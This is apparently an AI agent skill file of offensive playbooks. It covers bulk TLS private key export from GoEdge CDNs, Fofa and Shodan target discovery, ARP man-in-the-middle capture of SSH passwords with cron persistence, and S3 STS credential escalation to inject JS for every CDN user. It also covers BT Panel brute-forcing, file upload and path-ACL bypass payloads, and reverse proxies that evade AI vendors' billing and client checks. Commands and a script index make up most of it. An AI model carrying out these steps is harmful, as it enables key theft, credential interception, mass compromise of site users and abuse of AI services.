---
name: specialized-attack-playbooks
description: >-
  Specialized exploitation playbooks: GoEdge private key export, grey-market CDN forensics, ARP MITM, CDN→S3 STS chain, BT Panel+UniApp, AI IDE API reverse proxy, OCS+MinIO; includes references/scripts support file index. Use when applying specialized playbooks for GoEdge, CDN, ARP MITM, BT Panel, OCS, MinIO.
metadata:
  tags: [penetration-testing, red-team]
---

## Specialized Exploitation Playbooks (all inline)

### GoEdge CDN (port 8002) Bulk Private Key Export
```
Fingerprint: curl -s http://T:8002/ → {"message":"Welcome to API"} | POST /SSLCertService/findEnabledSSLCertConfig → requires X-Cloud-Access-Token
Vulnerability: findEnabledSSLCertConfig only checks authentication, not scope → any admin key can export all TLS private keys system-wide (keyData=plaintext PEM base64)
Two-step auth: POST /APIAccessTokenService/getAPIAccessToken {"accessKeyId":AK,"accessKey":SK,"type":"admin"} → data.token
          subsequent requests carry Header X-Cloud-Access-Token: <token>
Bulk extraction (Python): for id in range(1,500): POST /SSLCertService/findEnabledSSLCertConfig {"sslCertId":id} headers={token}
  → r.json()['data']['sslCertJSON'] base64 decode → json → dnsNames + keyData (base64 PEM private key) | skip b64=="bnVsbA==" (null)
Assets: Fofa app="GoEdge"&&port="8002" / Shodan http.title:"GoEdge" port:8002 / "Welcome to API" port:8002
Exploitation: private keys→MITM/traffic decryption/forged certificates | AK/SK credential reuse against other GoEdge instances | admin access to CDN edge nodes
```

### Grey-Market CDN Post-Exploitation Forensics (after compromising a CDN, figure out what it operates)
```
Five steps: ①Enumerate all certificates (IDs 1-500; expired/disabled ones still contain private keys, revealing historical operations) ②Initial keyword classification ③Real access verification (critical! don't trust only certificate domains;
      requests follow redirects to inspect the final landing page title/meta/h1/JS redirects) ④Reclassify by actual content ⑤Mark high-value targets
Keyword matrix (dnsNames classification): wallet phishing tokenpocket/tokenpoket (typosquatting)/metamask/trust | payment fraud paypal/wxpay/bayspay/147pay
  Adult paid site network xiuren/xrw/sood/laikantu/tuhaokan/kantu | pirate streaming 7she/acgzy/yiyiyi/dilige/80sjdy/mogudong
  VPN/proxy circumvention futo-on/xyou/gogocloud/douyinjiasu/tudoujiasu | mass site-network SEO 0x000/tc7/vn00/fc000/ikkk (programmatic wildcard redirect chains) | lottery fraud 0149/dh49/999pian (pian=scam)
High-value tagging: Grade A wallet/payment private keys within validity → MITM/HTTPS phishing green padlock | Grade B ACME auto-renewing certificates for continuous monitoring | Grade C AK/SK credential reuse+WHOIS correlation of operator's other assets
Identification traits (🔴very high): normal+adult+pirated content mixed on the same server | massive wildcard certificates for site networks | brand domain+typosquatted domain on the same CDN (insider operating phishing) | a single admin key can export all private keys (GoEdge has no isolation by default)
```

### ARP MITM on the Same L2 to Steal SSH Passwords (target on same subnet, password unknown)
```
Applicable: target on same L2 (same Hyper-V host/same VLAN)+an already compromised jump host+target SSH password unknown
🚨Key pitfall: arpspoof reports "couldn't arp for host" (libnet MAC resolution often times out on Hyper-V/CentOS7)
  Fix: ip neigh replace targetIP lladdr targetMAC dev eth0 nud permanent (pre-fill gateway too) → skips libnet resolution and arpspoof works normally
Deployment: echo 1>/proc/sys/net/ipv4/ip_forward | 4x arpspoof bidirectional (one process each for target↔gateway) | tcpdump -w x.pcap -s0 -C100 -W10 host target
  dsniff -i eth0 -w /tmp/dsniff.log (specifically captures SSH/FTP/HTTP plaintext passwords)
Persistence: crontab '*/2 * * * * /root/mitm_chk.sh' to fill gaps + rc.local autostart
Verify: pgrep -c arpspoof==4 | tcpdump -r x.pcap to check whether target traffic is captured
Event notification: hermes cron create 'every 2 minutes' --no-agent --deliver feishu:chat_id (notify only on hits: script checks for new dsniff log content→stdout output→delivery; silent when nothing new)
Cleanup: pkill arpspoof/tcpdump/dsniff | echo 0>ip_forward | remove mitm line from crontab | ip neigh del each entry | rm pcap/log
```

### Multi-Layer Domain Rotation CDN Anti-Blocking System → S3 STS Credential Escalation Attack Chain
```
Architecture identification: entry domain → JS redirect layer 1 (random subdomain+wildcard DNS) → redirect layer 2 → real business site (static Landing)
  CDN traits: Server: Xcdn | "Please access via the domain name" | 987dns.com domestic DNS scheduling (returns 0.0.0.0 overseas)
  Key breakthrough points:
    ①Real business site inline JS exposes mainDomains list (progressing layer by layer)+base64-encoded sub-site redirect config
    ②Deepest landing page references CDN-external origin resources (ug458.com/idcpc8.com, etc.)→ bypass CDN and hit origin directly
    ③Origin is S3 (AmazonS3 header/ListBucket public) → exposes bucket name
    ④Same site offers APK download → reverse-engineer to extract API domains+AES keys+STS acquisition path
    ⑤Register→login→JWT→/BBS/GetSTSToken → AWS STS temporary credentials (PutObject permission)
    ⑥S3 write = CDN origin tampering = JS injection for all users (equivalent to RCE)
  
  Technical details:
    AES-CBC encrypted API communication: key exposed in both frontend JS (lazyDecryptImg.js) and APK (.so strings)
    ASP.NET backend: infer from validation error format+traceId | form-urlencoded preferred (JSON may 415)
    Registration without verification: no SMS/no captcha/any phone number → batch registration possible
    STS over-authorization: normal user role gets s3:PutObject → overwrite CDN origin files
    S3 bucket ListBucket public: prefix parameter ineffective (CDN cache), but direct S3 domain connection allows full enumeration
  Reference: references/cdn-antiblock-s3-attack-chain.md
```

### BT Panel Penetration + UniApp/DCloud APK Reversing
```
=== BT Panel fingerprinting ===
Fingerprint: port 19362/8888/random high port + Cookie name contains 32-char MD5 hash + "_ssl" suffix (e.g. 721301c19a31e887cb1f5a5726fbaae5_ssl)
  Set-Cookie present in 404 responses = confirmed BT Panel; port 888 usually hosts phpMyAdmin (403=IP whitelist)
Security entrance: Newer BT Panel enforces a random 8-char path (/xxxxxxxx/); without guessing it you cannot enter the panel. All API endpoints are behind the security entrance path.
  Brute-force strategy: domain-related variants (bt+domain prefix) + common ops habits (admin888/bt123456/btpanel) + 8-char random (very low success rate)
  Bypass: no known universal bypass (2024+); old CVE-2023-38038 (phpmyadmin unauthenticated) only <=7.7
  Lateral thinking: multiple sites on the same IP share BT Panel → compromise a weak site → lateral to target site; BT Panel's default www user manages all sites

=== UniApp/DCloud APK reversing (extremely efficient) ===
Identify: assets/dcloud_uniplugins.json + assets/apps/<appid>/ + uni-jsframework.js
Core: all business logic is in JS/Vue files under assets/apps/<appid>/www/ (no need for jadx to decompile Java)
  API extraction: grep -r 'https\?://' assets/apps/ | filter baseURL/apiUrl/request config
  Auth: search token/key/secret/Authorization → hardcoded credentials commonly in config.js/env.js/manifest.json
  Encryption: search aes/encrypt/decrypt/sign → frontend encryption=plaintext (key must be in JS)
  WebSocket: search wss://ws:// → real-time communication backend address
Priority: manifest.json (appid/version/permissions) → config or env-related JS (API addresses) → page JS (business logic/IDOR)

=== ChengZi site builder (ChengZi/d3504.cn) SDK decryption ===
Scenario: adult/grey-market APP distribution landing pages commonly use ChengZi for no-form invitation+redirects+APK distribution
init3 interface: POST /web/<appkey>/<channel>/init3 → returns URL-safe base64-encoded XOR-encrypted data
Decrypt: base64url_decode → byte-by-byte XOR 0x96 → JSON (contains fu=download URL, ph=installer path, fm=redirect method)
  Script: scripts/chengzi_decrypt.py
Exploit: decrypt to get the real APK's Alibaba Cloud FC function URL → download APK → reverse-engineer to extract backend API
```

### AI IDE API Reverse Proxy/Key Leak Directory (discover and evaluate AI coding tool reverse proxy schemes)
```
Background: Cursor Web free API only has gemini-3-flash left since 2026-04, Claude all cut → getting Claude 4.6+ requires other channels
Available options: freemodel-cc-proxy (free, FreeModel real Claude, disguises Claude Code fingerprint to bypass 403, Opus4.8/Sonnet4.6) | WindsurfAPI (dwgx, Windsurf gRPC to API, 100+ models, account pool rotation)
  askalf/dario (Claude Pro/Max subscription to API, bypasses headless billing) | bypass/chatgpt-adapter (xllm-go, aggregates multiple reverse-engineered interfaces into OpenAI format)
Deprecated: cursor2api/cursor2api-go (only gemini-3-flash left) | Auxiliary: claude-tap (MITM intercepts real AI Agent traffic to study system prompts/tool calls)
GitHub search method: api.github.com/search/repositories?q=cursor+api+reverse+proxy&sort=stars → filter desc → /repos/<o>/<r>/readme (base64 decode and read) → /search/issues check latest status
Keywords: cursor api reverse proxy / cursor workos token / claude proxy cursor / AI IDE api reverse engineering
```

### OCS Online Customer Service System Penetration + MinIO Object Storage Exploitation
```
Discovery entry: landing page HTML customer service link exposes OCS domain (e.g. leiyushan.com) → Playwright loads SPA and intercepts real API calls
Auth flow: POST /api/v1/v/init {cid,vid} → data.tk = visitor token; subsequent requests carry header x-v-token: <token>
Core APIs: /api/v1/v/bc (start chat) /api/v1/v/oss/sign (get upload signature) /api/v1/v/message/send (send message)
Upload chain: GET /api/v1/v/oss/sign → {sn,et,ul,ulw,dir,cid,og} → POST https://UL/api/v1/f/wj/tr
  Request headers: sign=<sn>, expTime=<et>  Form: file=@file, cid=<cid>, dir=<dir>, og=<og>, fn=<filename>, fg=0
Blacklist bypass (extensions outside whitelist are blocked):
  ✓ .jsp.jpg (double extension, last ext passes check) ✓ .jsp%00.jpg (null byte truncation) ✓ .jsp;.jpg (Tomcat path parameter)
  ✗ .jsp/.jspx/.JSP/.Jsp/war/php/py/sh/xml/svg/html/txt/json/yaml/properties/sql/doc/ini/conf
⚠️ Files are stored in MinIO object storage=static objects and won't be executed by Tomcat (writing into webroot is required for RCE)
  Verify: curl https://UL/bucket/dir/date/filename → returns file contents (plain text, not executed)
dir parameter traversal: sign service does not validate dir content (always returns a fixed bucket sign); upload service checks bucket permissions
  dir=conf → 500 (tried writing to conf bucket but insufficient permission) dir=../../ → 500 (traversal rejected)
MinIO Console (port 9001): POST /api/v1/login {"accessKey":"X","secretKey":"Y"} → 403=invalid Login
  CVE-2023-28432: POST /minio/health/cluster?verify → patched in newer versions (returns BadRequest, doesn't leak env)
CDN layer identification (response size fingerprint):
  CDN WAF block page ~2000 bytes | WSCN JS challenge page ~6000 bytes (Embed Iframe) | nginx 404 = 146 bytes
  Spring Boot JSON 404 ~100 bytes | Tomcat HTML 404 ~435 bytes
nginx method restriction: admin paths (/api/v1/a/ /api/v1/s/) only allow GET → POST returns 405
WSCN Wangsu CDN JS challenge: Playwright passes automatically | path whitelist is independent of JS challenge (after passing the challenge, still blocked by path ACL)
Spring Boot path traversal: /c/..;/path → bypasses nginx path ACL to reach Spring Boot (semicolon=Tomcat path parameter truncation)
BT Panel entrance: Set-Cookie leaks cookie name → entrance path is a random 8-char string that cannot be derived, only brute-forced
Longteng CDN: TLS certificate exposes all associated domains | Server header exposes origin OS version
```

## Support File Index

```
=== references/ attack chain records ===
cdn-antiblock-s3-attack-chain.md        Multi-layer domain rotation CDN anti-blocking→S3 STS credential escalation chain
faka-system-attack-chain.md             Card-selling system (XHFAKA/Xinghai) enumeration/second-order XSS/lockout bypass/WAF blind spots
ocs-im-system-attack-chain.md           OCS online customer service IM system full attack chain
ocs-minio-upload-attack-chain.md        OCS upload→MinIO object storage exploitation chain
chinese-app-distribution-pentest.md     Chinese grey-market APP distribution landing page penetration (ChengZi/FC/CDN)
phpcms-v9-attack-surface.md             PHPCMS V9 attack surface

=== references/ CDN/Spring/WebSocket bypass ===
spring-boot-cdn-bypass.md               Spring Boot Actuator path traversal+interceptor bypass
cdn-waf-bypass-spring-boot.md           CDN WAF bypass (502/JS challenge)+Spring backend
cdn-bypass-gccdn-ocs.md                 GCCDN/Wangsu response filtering bypass
cdn-websocket-bypass-spring-auth.md     WebSocket upgrade bypasses CDN to reach Spring
stomp-websocket-cdn-bypass.md           STOMP over SockJS CDN bypass
sockjs-stomp-exploitation.md            SockJS/STOMP privilege escalation+SpEL injection
spring-stomp-sockjs-exploitation.md     Spring STOMP auth+unauthorized subscription

=== references/ nginx/PHP fingerprinting ===
nginx-pathinfo-bypass-and-fingerprint.md   PATH_INFO bypasses deny+response size fingerprint
nginx-php-fingerprint-bypass.md            nginx/PHP-FPM differential fingerprinting
nginx-404-differential-fingerprinting.md   catch-all vs real 404 differential enumeration

=== references/ APK reversing ===
uniapp-apk-reverse-engineering.md       UniApp/DCloud full reversing (JS/.so/.dat)
uniapp-apk-reversing.md                 UniApp reversing quick reference (RC4 deobfuscation+domain discovery)
uniapp-dcloud-apk-reversing.md          DCloud structure+HTTPDNS identification
bt-panel-attack-methodology.md          BT Panel fingerprint+entrance brute force+lateral movement

=== scripts/ ===
js_rc4_deobfuscate.js       JS RC4+string array rotation deobfuscation (extract→node decode)
chengzi_decrypt.py          ChengZi site builder init3 XOR decryption (fu download URL)
decrypt_aes_cbc_api.py      AES-CBC encrypted API communication decryption template (hardcoded key/iv)
s3_sts_exploit.py           AWS S3 STS temporary credential exploitation (verify/list directory/write/permission enumeration)
stomp_sockjs_exploit.py     STOMP over SockJS exploitation template (CDN bypass+auth+injection)
spring_stomp_exploit.py     Spring STOMP unauthorized subscription/send
```
